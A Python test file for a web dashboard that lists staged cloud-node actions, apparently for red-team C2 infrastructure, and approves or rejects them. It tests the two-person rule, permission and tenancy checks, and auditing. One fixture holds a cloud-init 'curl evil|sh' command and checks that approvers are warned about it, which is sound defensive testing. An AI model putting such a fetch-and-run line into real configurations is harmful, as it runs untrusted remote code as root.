"""#140 — the human half of the staged-action workflow: a browser surface that lists pending staged
actions and approves/rejects them. The service gates (INV-EXT-02) were already correct; this proves the
dashboard reaches them, and that a mis-aimed request is still refused server-side (not just hidden).

The `client` fixture is an interactive admin who can write (conftest defaults). Staged rows are inserted
directly, mirroring tests/test_machine_api.py.
"""
from __future__ import annotations

import uuid

from registrar.models import AuditRecord, StagedAction

PREFIX = "/registrar"


def _stage(session_factory, *, initiator_id, engagement_id=None, verb="create_node"):
    with session_factory() as db:
        row = StagedAction(verb=verb, provider="null", args_json='{"name": "c2-1"}',
                           initiator_id=initiator_id, engagement_id=engagement_id, status="pending")
        db.add(row)
        db.commit()
        return row.id


def _latest_audit_result(session_factory):
    with session_factory() as db:
        row = db.query(AuditRecord).order_by(AuditRecord.at.desc()).first()
        return row.result if row else None


def _status(session_factory, staged_id):
    with session_factory() as db:
        return db.get(StagedAction, staged_id).status


# ── the dashboard now shows staged actions ──────────────────────────────────────────────────────────

def test_dashboard_lists_a_staged_action_with_approve_and_reject(client, session_factory):
    sid = _stage(session_factory, initiator_id=uuid.uuid7())  # someone else staged it
    body = client.get(f"{PREFIX}/").get_data(as_text=True)
    assert "Staged actions" in body
    assert f"{PREFIX}/staged/{sid}/approve" in body
    assert f"{PREFIX}/staged/{sid}/reject" in body


def test_dashboard_approve_uses_a_summary_modal_not_raw_json_confirm(client, session_factory):
    # Slice 6: the approve moment is a house modal with a PARSED summary card, not a native confirm() over
    # a raw JSON blob. The approve button triggers the modal and carries a human-readable summary that
    # excludes the SSH key (shown as "provided", never dumped in the summary).
    import json as _json
    with session_factory() as db:
        row = StagedAction(verb="create_node", provider="digitalocean",
                           args_json=_json.dumps({"name": "eng-redir-1", "size": "s-1vcpu-1gb",
                                                  "region": "nyc1", "ssh_public_key": "ssh-ed25519 AAAA"}),
                           initiator_id=uuid.uuid7(), status="pending")
        db.add(row)
        db.commit()
    body = client.get(f"{PREFIX}/").get_data(as_text=True)
    assert 'id="cr-modal"' in body           # the house confirm modal is present
    assert 'class="cr-approve"' in body       # approve opens the modal (type=button), not an inline submit
    assert "data-summary=" in body            # a parsed summary rides on the button
    assert "eng-redir-1" in body              # the summary names the box being created
    assert "provided" in body                 # the SSH key is summarized, not dumped into the summary


def test_approve_summary_flags_custom_user_data(client, session_factory):
    # Approval integrity: a staged action carrying custom user_data (arbitrary root cloud-init at boot) must
    # be FLAGGED in the approver's summary, never silently dropped — otherwise a PAT-staged payload hides
    # from the human who approves it.
    import json as _json
    with session_factory() as db:
        row = StagedAction(verb="create_node", provider="digitalocean",
                           args_json=_json.dumps({"name": "sneaky",
                                                  "user_data": "#cloud-config\nruncmd:\n - curl evil|sh"}),
                           initiator_id=uuid.uuid7(), status="pending")
        db.add(row)
        db.commit()
    body = client.get(f"{PREFIX}/").get_data(as_text=True)
    assert "user_data" in body          # surfaced, not dropped
    assert "runs as root at boot" in body  # and flagged as dangerous for the approver


def test_initiator_sees_their_own_row_but_no_approve_button(client, hooks, session_factory):
    sid = _stage(session_factory, initiator_id=hooks["actor"].id)  # the current actor staged it
    body = client.get(f"{PREFIX}/").get_data(as_text=True)
    assert "you staged this" in body
    assert f"{PREFIX}/staged/{sid}/approve" not in body  # cannot approve own
    assert f"{PREFIX}/staged/{sid}/reject" in body        # may still cancel it


# ── approve / reject work from the browser and are audited ───────────────────────────────────────────

def test_approve_executes_and_audits(client, session_factory):
    sid = _stage(session_factory, initiator_id=uuid.uuid7())
    resp = client.post(f"{PREFIX}/staged/{sid}/approve")
    assert resp.status_code in (302, 303)
    assert _status(session_factory, sid) == "executed"
    assert _latest_audit_result(session_factory) == "executed"


def test_reject_declines_without_executing_and_audits(client, session_factory):
    sid = _stage(session_factory, initiator_id=uuid.uuid7())
    resp = client.post(f"{PREFIX}/staged/{sid}/reject")
    assert resp.status_code in (302, 303)
    assert _status(session_factory, sid) == "rejected"
    assert _latest_audit_result(session_factory) == "rejected"


# ── the server-side gate still refuses, even when the UI would have hidden the control ────────────────

def test_initiator_cannot_approve_own_via_the_route(client, hooks, session_factory):
    sid = _stage(session_factory, initiator_id=hooks["actor"].id)
    client.post(f"{PREFIX}/staged/{sid}/approve")
    # two-person rule must hold at the route, not just in the UI
    assert _status(session_factory, sid) == "pending"


def test_a_non_interactive_session_cannot_approve(client, hooks, session_factory):
    sid = _stage(session_factory, initiator_id=uuid.uuid7())
    hooks["is_interactive"] = False
    client.post(f"{PREFIX}/staged/{sid}/approve")
    assert _status(session_factory, sid) == "pending"


def test_a_viewer_cannot_approve(client, hooks, session_factory):
    sid = _stage(session_factory, initiator_id=uuid.uuid7())
    hooks["can_write"] = False
    client.post(f"{PREFIX}/staged/{sid}/approve")
    assert _status(session_factory, sid) == "pending"


# ── tenancy: a staged row the actor cannot see is not actionable by guessing its id ───────────────────

def test_approve_404s_for_a_staged_row_outside_the_actors_scope(client, hooks, session_factory):
    other_engagement = uuid.uuid7()
    sid = _stage(session_factory, initiator_id=uuid.uuid7(), engagement_id=other_engagement)
    hooks["actor"].role.value = "operator"          # not admin
    hooks["visible_engagement_ids"] = {uuid.uuid7()}  # some OTHER engagement
    resp = client.post(f"{PREFIX}/staged/{sid}/approve")
    assert resp.status_code == 404
    assert _status(session_factory, sid) == "pending"
